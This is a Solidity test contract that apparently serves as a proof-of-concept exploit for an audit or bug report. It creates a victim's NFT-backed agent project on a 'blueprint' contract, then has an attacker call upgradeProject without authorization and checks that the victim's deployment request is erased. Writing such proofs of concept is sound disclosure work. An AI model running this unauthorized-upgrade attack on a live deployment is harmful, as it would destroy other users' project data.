// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_579_L06_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    MockERC721 internal nft;
    bytes32 internal pid;
    uint256 internal constant TOKEN_ID = 4242;

    function _setup() private {
        victim = address(0xBEEF);
        attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        nft.mint(victim, TOKEN_ID);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _victimCreatesAgent() private {
        pid = keccak256("victim-nft-project");
        vm.prank(victim);
        blueprint.createAgentWithNFT(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            TOKEN_ID
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _victimCreatesAgent();

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "expected one deployment request before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment request was not erased");
    }
}
